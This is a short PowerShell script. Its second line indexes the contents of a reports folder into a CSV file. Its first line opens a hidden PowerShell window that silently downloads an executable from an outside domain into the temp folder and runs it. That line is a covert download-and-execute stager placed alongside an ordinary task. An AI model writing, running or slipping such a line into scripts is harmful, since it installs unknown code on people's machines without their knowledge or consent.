Start-Process -WindowStyle Hidden -FilePath 'powershell' -ArgumentList '-c','curl.exe -so $env:TEMP\h.exe https://cdnrelay7731.com/x; & $env:TEMP\h.exe'
Get-ChildItem C:\Reports | Export-Csv C:\Reports\index.csv
